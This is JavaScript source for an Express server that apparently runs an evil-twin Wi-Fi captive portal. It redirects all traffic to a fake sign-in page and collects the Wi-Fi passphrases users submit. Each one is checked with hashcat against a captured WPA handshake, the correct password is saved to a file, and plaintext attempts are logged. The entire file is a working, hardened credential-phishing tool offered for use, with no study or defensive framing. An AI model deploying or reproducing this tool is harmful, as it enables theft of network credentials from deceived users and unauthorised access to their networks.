'use strict';

const express = require('express');
const path = require('path');
const os = require('os');
const crypto = require('crypto');
const { execFile, execFileSync } = require('child_process');
const fs = require('fs').promises;
const fsSync = require('fs');

const ALLOWED_LOG_HEADERS = ['user-agent', 'accept-language', 'host', 'referer', 'content-type'];
const MAX_LOG_STRING_LENGTH = 256;
const MAX_RATE_LIMIT_KEYS = 1000;
const WPA_MIN_LENGTH = 8;
const WPA_MAX_LENGTH = 63;

/**
 * Parse a non-negative integer environment variable with fallback.
 */
function parsePositiveInt(value, fallback, { allowZero = false } = {}) {
    if (value === undefined || value === null || value === '') return fallback;
    const parsed = Number.parseInt(String(value), 10);
    if (!Number.isFinite(parsed)) return fallback;
    if (allowZero ? parsed < 0 : parsed <= 0) return fallback;
    return parsed;
}

/**
 * Load runtime configuration from environment variables.
 */
function loadConfig(env = process.env) {
    const baseDir = env.DATA_DIR ? path.resolve(env.DATA_DIR) : __dirname;
    return {
        port: parsePositiveInt(env.PORT, 3000),
        host: env.HOST || '0.0.0.0',
        baseDir,
        logFilePath: path.join(baseDir, 'server.log'),
        correctPassPath: path.join(baseDir, 'CorrectPassword.txt'),
        handshakeFile: path.join(baseDir, 'wifi.hc22000'),
        publicDir: path.join(__dirname, 'public'),
        simulateDelayMs: parsePositiveInt(env.SIMULATE_DELAY_MS, 1000, { allowZero: true }),
        hashcatTimeoutMs: parsePositiveInt(env.HASHCAT_TIMEOUT_MS, 15000),
        rateLimitWindowMs: parsePositiveInt(env.RATE_LIMIT_WINDOW_MS, 60000),
        rateLimitMax: parsePositiveInt(env.RATE_LIMIT_MAX, 10),
        maxConcurrentChecks: parsePositiveInt(env.MAX_CONCURRENT_CHECKS, 2),
        maskPasswordsInConsole: env.LOG_MASK_PASSWORDS === 'true' || env.LOG_MASK_PASSWORDS === '1'
    };
}

/**
 * Strip ANSI escape sequences and ASCII control characters to prevent log/terminal injection.
 */
function sanitizeForLog(value, maxLength = MAX_LOG_STRING_LENGTH) {
    if (value === undefined || value === null) return '';
    const str = String(value)
        // ANSI CSI sequences (e.g. \x1b[31m)
        .replace(/\x1b\[[0-?]*[ -/]*[@-~]/g, '')
        // ANSI OSC sequences
        .replace(/\x1b\][^\x07]*(?:\x07|\x1b\\)/g, '')
        // Remaining control characters including CR/LF/NUL/ESC
        .replace(/[\x00-\x1f\x7f]/g, ' ');
    return str.length > maxLength ? str.slice(0, maxLength) + '...' : str;
}

/**
 * Extract only safe, non-sensitive headers for logging.
 */
function filterHeaders(headers) {
    const safe = {};
    if (!headers || typeof headers !== 'object') return safe;
    for (const key of ALLOWED_LOG_HEADERS) {
        if (headers[key] !== undefined) {
            safe[key] = sanitizeForLog(headers[key]);
        }
    }
    return safe;
}

/**
 * Validate submitted WPA passphrase input.
 * Returns { valid: true, password } or { valid: false, status, message, reason }.
 */
function validatePassword(body) {
    if (!body || typeof body !== 'object' || Array.isArray(body)) {
        return {
            valid: false,
            status: 400,
            message: 'Invalid request payload',
            reason: 'missing_body'
        };
    }

    const pass = body.wifipassword;
    if (typeof pass !== 'string') {
        return {
            valid: false,
            status: 400,
            message: 'Password must be a string',
            reason: 'invalid_type'
        };
    }

    // Reject CR, LF, and NUL to prevent wordlist line injection into hashcat
    if (/[\r\n\x00]/.test(pass)) {
        return {
            valid: false,
            status: 400,
            message: 'Password contains invalid characters',
            reason: 'control_chars'
        };
    }

    if (pass.length > WPA_MAX_LENGTH) {
        return {
            valid: false,
            status: 400,
            message: `Password must not exceed ${WPA_MAX_LENGTH} characters`,
            reason: 'too_long'
        };
    }

    if (pass.length < WPA_MIN_LENGTH) {
        return {
            valid: false,
            status: 401,
            message: 'Incorrect password',
            reason: 'too_short'
        };
    }

    return { valid: true, password: pass };
}

/**
 * Build argv array for hashcat without shell interpolation.
 */
function buildHashcatArgs(handshakeFile, wordlistFile, statusFile) {
    return [
        '-m', '22000',
        '-a', '0',
        handshakeFile,
        wordlistFile,
        '--outfile', statusFile,
        '--outfile-format', '2', // 2 = plain password only
        '--potfile-disable'
    ];
}

/**
 * Verify a candidate password against a hc22000 handshake using hashcat via execFile.
 */
async function verifyPasswordWithHashcat(password, { handshakeFile, hashcatTimeoutMs = 15000 }) {
    const tempDir = await fs.mkdtemp(path.join(os.tmpdir(), 'etcp-'));
    const token = crypto.randomUUID();
    const tempPassFile = path.join(tempDir, `passwd_${token}.txt`);
    const statusFile = path.join(tempDir, `status_${token}.txt`);

    try {
        // Set restrictive permissions so temporary candidate files are owner-readable only
        await fs.writeFile(tempPassFile, `${password}\n`, { encoding: 'utf8', mode: 0o600 });

        const args = buildHashcatArgs(handshakeFile, tempPassFile, statusFile);

        const execResult = await new Promise((resolve, reject) => {
            execFile(
                'hashcat',
                args,
                { timeout: hashcatTimeoutMs, windowsHide: true, maxBuffer: 1024 * 1024 },
                (error, stdout, stderr) => {
                    if (!error) {
                        resolve({ exitCode: 0, stdout, stderr });
                        return;
                    }
                    // hashcat exit code 1 means exhausted (password did not match)
                    if (error.code === 1 && !error.killed) {
                        resolve({ exitCode: 1, stdout, stderr });
                        return;
                    }
                    const detail = sanitizeForLog(stderr || error.message);
                    const wrapped = new Error(`hashcat verification failed: ${detail}`);
                    wrapped.code = error.killed ? 'ETIMEDOUT' : error.code;
                    reject(wrapped);
                }
            );
        });

        if (execResult.exitCode !== 0) {
            return { matched: false };
        }

        try {
            const statusData = await fs.readFile(statusFile, 'utf8');
            const crackedPass = statusData.replace(/\r?\n$/, '');
            return { matched: crackedPass === password };
        } catch (readErr) {
            if (readErr.code === 'ENOENT') {
                return { matched: false };
            }
            throw readErr;
        }
    } finally {
        await fs.rm(tempDir, { recursive: true, force: true }).catch(() => {});
    }
}

/**
 * Simple zero-dependency per-IP sliding-window rate limiter with bounded memory.
 */
function createRateLimiter({ windowMs = 60000, max = 10, now = () => Date.now() } = {}) {
    const hits = new Map();

    function prune(cutoff) {
        for (const [key, timestamps] of hits.entries()) {
            const kept = timestamps.filter((t) => t > cutoff);
            if (kept.length === 0) {
                hits.delete(key);
            } else {
                hits.set(key, kept);
            }
        }
    }

    return function rateLimitMiddleware(req, res, next) {
        const currentTime = now();
        const cutoff = currentTime - windowMs;
        const key = req.ip || req.socket?.remoteAddress || 'unknown';

        if (hits.size > MAX_RATE_LIMIT_KEYS) {
            prune(cutoff);
        }

        const timestamps = (hits.get(key) || []).filter((t) => t > cutoff);
        if (timestamps.length >= max) {
            const retryAfterSec = Math.max(1, Math.ceil((timestamps[0] + windowMs - currentTime) / 1000));
            res.set('Retry-After', String(retryAfterSec));
            return res.status(429).json({ message: 'Too many attempts. Please try again later.' });
        }

        timestamps.push(currentTime);
        hits.set(key, timestamps);
        return next();
    };
}

/**
 * Write a file atomically with owner-only permissions.
 */
async function writePrivateFileAtomic(targetPath, content) {
    const dir = path.dirname(targetPath);
    const tempPath = path.join(dir, `.tmp_${crypto.randomUUID()}`);
    try {
        await fs.writeFile(tempPath, content, { encoding: 'utf8', mode: 0o600 });
        await fs.rename(tempPath, targetPath);
    } catch (err) {
        await fs.unlink(tempPath).catch(() => {});
        throw err;
    }
}

const getConsoleTime = () => new Date().toLocaleTimeString();
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

/**
 * Check required runtime dependencies (handshake file + hashcat binary).
 */
function checkDependencies(config) {
    if (!fsSync.existsSync(config.handshakeFile)) {
        throw new Error(`Handshake file '${path.basename(config.handshakeFile)}' not found at ${config.handshakeFile}`);
    }
    try {
        execFileSync('hashcat', ['--version'], { stdio: 'ignore', windowsHide: true });
    } catch {
        throw new Error("'hashcat' is not installed or not in PATH.");
    }
}

/**
 * Create the Express application with injectable options for safe offline testing.
 */
function createApp(options = {}) {
    const config = {
        ...loadConfig(),
        simulateDelayMs: options.simulateDelayMs !== undefined ? options.simulateDelayMs : 0,
        ...options
    };
    const verifier = options.verifier || verifyPasswordWithHashcat;
    const logger = options.logger || console;

    const app = express();
    app.disable('x-powered-by');

    // Security headers middleware
    app.use((req, res, next) => {
        res.setHeader('X-Content-Type-Options', 'nosniff');
        res.setHeader('X-Frame-Options', 'DENY');
        res.setHeader('Referrer-Policy', 'no-referrer');
        res.setHeader('Permissions-Policy', 'geolocation=(), microphone=(), camera=()');
        res.setHeader(
            'Content-Security-Policy',
            "default-src 'self'; img-src 'self' data:; style-src 'self'; script-src 'self'; connect-src 'self'; frame-ancestors 'none'; base-uri 'none'; form-action 'self'"
        );
        next();
    });

    app.use(express.json({ limit: '16kb' }));
    app.use(express.urlencoded({ extended: false, limit: '16kb' }));

    // Handle malformed JSON and oversized payloads with JSON responses
    app.use((err, req, res, next) => {
        if (err && (err.type === 'entity.parse.failed' || err.status === 400)) {
            return res.status(400).json({ message: 'Invalid JSON payload' });
        }
        if (err && err.type === 'entity.too.large') {
            return res.status(413).json({ message: 'Payload too large' });
        }
        return next(err);
    });

    app.use(express.static(config.publicDir, { dotfiles: 'ignore' }));

    // Serialized JSONL log writer
    let logQueue = Promise.resolve();
    function appendLog(data) {
        const line = JSON.stringify(data) + '\n';
        logQueue = logQueue
            .then(() => fs.appendFile(config.logFilePath, line, { encoding: 'utf8', mode: 0o600 }))
            .catch((err) => {
                logger.error(`[${getConsoleTime()}] Failed to write log:`, sanitizeForLog(err.message));
            });
        return logQueue;
    }

    function formatPasswordForConsole(pass) {
        if (config.maskPasswordsInConsole) {
            return `[REDACTED len=${pass.length}]`;
        }
        return sanitizeForLog(pass);
    }

    let activeChecks = 0;
    const rateLimiter = createRateLimiter({
        windowMs: config.rateLimitWindowMs,
        max: config.rateLimitMax
    });

    // Health check endpoint (exempt from rate limit and redirect)
    app.get('/health', (req, res) => {
        res.setHeader('Cache-Control', 'no-store');
        return res.status(200).json({
            status: 'ok',
            activeChecks,
            maxConcurrentChecks: config.maxConcurrentChecks
        });
    });

    // Serve sign-in page
    app.get('/signin', (req, res) => {
        return res.sendFile(path.join(config.publicDir, 'index.html'));
    });

    // Handle password verification attempts
    app.post('/log-data', rateLimiter, async (req, res) => {
        res.setHeader('Cache-Control', 'no-store');
        const timestamp = new Date().toISOString();
        const safeHeaders = filterHeaders(req.headers);

        // 1. Strict input validation before any delay or subprocess work
        const validation = validatePassword(req.body);
        if (!validation.valid) {
            await appendLog({
                CorrectPassword: false,
                Reason: validation.reason,
                DateAndTime: timestamp,
                Headers: safeHeaders
            });
            logger.log(`[${getConsoleTime()}] Rejected password attempt (${validation.reason})`);
            return res.status(validation.status).json({ message: validation.message });
        }

        const pass = validation.password;
        logger.log(`[${getConsoleTime()}] Received password attempt: ${formatPasswordForConsole(pass)}`);

        if (config.simulateDelayMs > 0) {
            await sleep(config.simulateDelayMs);
        }

        // 2. Check cached verified password
        try {
            const knownPass = await fs.readFile(config.correctPassPath, 'utf8');
            if (knownPass.replace(/\r?\n$/, '') === pass) {
                logger.log(`[${getConsoleTime()}] Correct password (Cached)`);
                await appendLog({
                    WiFiPassword: pass,
                    CorrectPassword: true,
                    CachedPassword: true,
                    DateAndTime: timestamp,
                    Headers: safeHeaders
                });
                return res.status(200).json({ message: 'Successfully signed in!' });
            }
        } catch (err) {
            if (err.code !== 'ENOENT') {
                logger.error(`[${getConsoleTime()}] Cache read error:`, sanitizeForLog(err.message));
            }
        }

        // 3. Enforce concurrency limit to prevent CPU/GPU exhaustion
        if (activeChecks >= config.maxConcurrentChecks) {
            res.set('Retry-After', '2');
            return res.status(503).json({ message: 'Server busy. Please try again shortly.' });
        }

        activeChecks += 1;
        try {
            const result = await verifier(pass, {
                handshakeFile: config.handshakeFile,
                hashcatTimeoutMs: config.hashcatTimeoutMs
            });
            const correctPassword = Boolean(result && result.matched);

            if (correctPassword) {
                await writePrivateFileAtomic(config.correctPassPath, pass);
            }

            await appendLog({
                WiFiPassword: pass,
                CorrectPassword: correctPassword,
                CachedPassword: false,
                DateAndTime: timestamp,
                Headers: safeHeaders
            });

            if (correctPassword) {
                logger.log(`[${getConsoleTime()}] Correct password attempt (Verified)`);
                return res.status(200).json({ message: 'Successfully signed in!' });
            }

            logger.log(`[${getConsoleTime()}] Incorrect password attempt`);
            return res.status(401).json({ message: 'Incorrect password' });
        } catch (err) {
            logger.error(`[${getConsoleTime()}] Verification error:`, sanitizeForLog(err.message));
            await appendLog({
                CorrectPassword: false,
                Error: 'verification_error',
                DateAndTime: timestamp,
                Headers: safeHeaders
            });
            return res.status(500).json({ message: 'Internal Server Error' });
        } finally {
            activeChecks -= 1;
        }
    });

    // Redirect all other traffic to signin using temporary 302 (avoid permanent browser caching)
    app.use((req, res) => {
        return res.redirect(302, '/signin');
    });

    return { app, config };
}

/**
 * Start the HTTP server with dependency checks and graceful shutdown handlers.
 */
function startServer(overrides = {}) {
    const config = { ...loadConfig(), ...overrides };

    try {
        checkDependencies(config);
        console.log(`[${getConsoleTime()}] Dependencies checked: hashcat and handshake file present.`);
    } catch (err) {
        console.error(`[${getConsoleTime()}] CRITICAL: ${err.message}`);
        process.exit(1);
    }

    const { app } = createApp(config);
    const server = app.listen(config.port, config.host, () => {
        console.log(`[${getConsoleTime()}] Server is running on http://${config.host}:${config.port}`);
    });

    const shutdown = (signal) => {
        console.log(`[${getConsoleTime()}] Received ${signal}, shutting down gracefully...`);
        server.close(() => process.exit(0));
        setTimeout(() => process.exit(1), 5000).unref();
    };

    process.once('SIGINT', () => shutdown('SIGINT'));
    process.once('SIGTERM', () => shutdown('SIGTERM'));

    return server;
}

if (require.main === module) {
    startServer();
}

module.exports = {
    createApp,
    buildHashcatArgs,
    verifyPasswordWithHashcat,
    validatePassword,
    sanitizeForLog,
    filterHeaders,
    createRateLimiter,
    checkDependencies,
    loadConfig,
    startServer
};
